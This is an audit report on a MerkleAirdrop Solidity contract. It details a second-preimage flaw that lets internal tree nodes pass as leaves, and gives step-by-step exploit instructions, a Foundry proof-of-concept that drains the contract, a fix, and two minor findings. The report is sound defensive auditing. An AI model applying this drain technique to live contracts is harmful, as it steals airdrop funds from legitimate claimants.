# QuillShield BSA Audit: case-04 (MerkleAirdrop, partial payouts)

Skill: quillai-network/quillshield_skills @ 0cd0057d3b6b0e50e4a0e04807773d7fae0f1aaf. Methodology: Behavioral State Analysis + selected layers.

## Phase 1: Behavioral Decomposition

```
Contract: MerkleAirdrop
Type: Token distribution (DeFi-lite)
States: merkleRoot, payouts[leaf]
Key Invariants:
  - only leaves committed in the tree can be paid
  - payouts[leaf] <= amount(leaf)
  - Σ payouts <= Σ amounts in tree
Privileged Roles: owner (setMerkleRoot)
Value Entry/Exit Points: token funding in; claim() out to receiver
```

Engines: ETE Yes, ACTE Yes, SITE Lite. Layers: Signature & Replay (hash/encoding collision checks), Input & Arithmetic, State Invariant, External Call (SafeERC20 used), Semantic Guard. Reentrancy: state updated before transfer. Oracle, Proxy, DoS: N/A.

## Phase 2: Threat Modeling

- ETE: exit only via `claim`; amount bound is the leaf's `amount`.
- ACTE: `setMerkleRoot` onlyOwner (F-2). `claim` is permissionless but pays the leaf's receiver.
- Encoding check: leaf = `keccak256(abi.encodePacked(uint96, address, uint256))` = keccak of exactly 64 bytes, the same preimage size as an internal node `keccak256(a || b)`. No leaf/node domain separation (F-1).

## Findings

### [F-1] Merkle second-preimage: internal nodes are accepted as leaves, draining the airdrop
Severity: High  |  Confidence: 95%
Location: src/Contract.sol#L28-L49 (leaf L37, verifyProof L51-L66), claim()
Root Cause: The leaf preimage is 12 + 20 + 32 = 64 bytes, identical in length to an internal node preimage `(left || right)`. Any internal node's sorted children `(lo, hi)` decode as `nonce = lo[0:12]`, `receiver = lo[12:32]`, `amount = uint256(hi)`, whose "leaf hash" equals the node itself and verifies with the shorter proof. `amount` is a 256-bit hash value, so the `payouts[leaf] + payout <= amount` cap is effectively unlimited.
Exploit:
1. Take any two sibling nodes (lo, hi) from the public tree.
2. Call `claim(uint96(lo>>160), address(uint160(lo)), uint256(hi), balance, proofFromParent)`.
3. The contract sends its full balance to `address(uint160(lo))`.
Impact: Anyone can empty the contract in one call. Funds go to a hash-derived address nobody controls, so all legitimate claimants lose 100% of the airdrop.
Fix: Domain-separate leaves: `leaf = keccak256(bytes.concat(keccak256(abi.encode(nonce, receiver, amount))))` (OpenZeppelin double-hash), or use `MerkleProof` with a leaf preimage length other than 64 bytes.
PoC (Foundry, PASS):
```solidity
function test_internalNodeAsLeafDrains() public {
    // 4-leaf tree l0..l3, n01 = h(l0,l1), n23 = h(l2,l3), root = h(n01,n23)
    ...
    t.transfer(address(a), 400e18);
    (bytes32 lo, bytes32 hi) = l0 <= l1 ? (l0, l1) : (l1, l0);
    bytes32[] memory proof = new bytes32[](1);
    proof[0] = n23;
    a.claim(uint96(uint256(lo) >> 160), address(uint160(uint256(lo))), uint256(hi), 400e18, proof);
    assertEq(t.balanceOf(address(a)), 0);
}
```

### [F-2] Owner can replace the Merkle root at any time
Severity: Low  |  Confidence: 15%
Location: src/Contract.sol#L23-L25, setMerkleRoot()
Root Cause: No timelock or claim-period rules; a compromised or malicious owner can redirect all unclaimed tokens with a new root. No rescue function for unclaimed tokens either.

### [F-3] No proof-length limit; empty proof accepted when leaf == root
Severity: Low (Info)  |  Confidence: 10%
Location: src/Contract.sol#L51-L66, verifyProof()
Root Cause: A zero-length proof verifies a leaf equal to the root, and proof length is unbounded. Not exploitable on its own.

## Score Summary

| ID | Severity | Confidence | PoC |
|---|---|---|---|
| F-1 | High | 95% | confirmed |
| F-2 | Low | 15% | n/a |
| F-3 | Low | 10% | n/a |
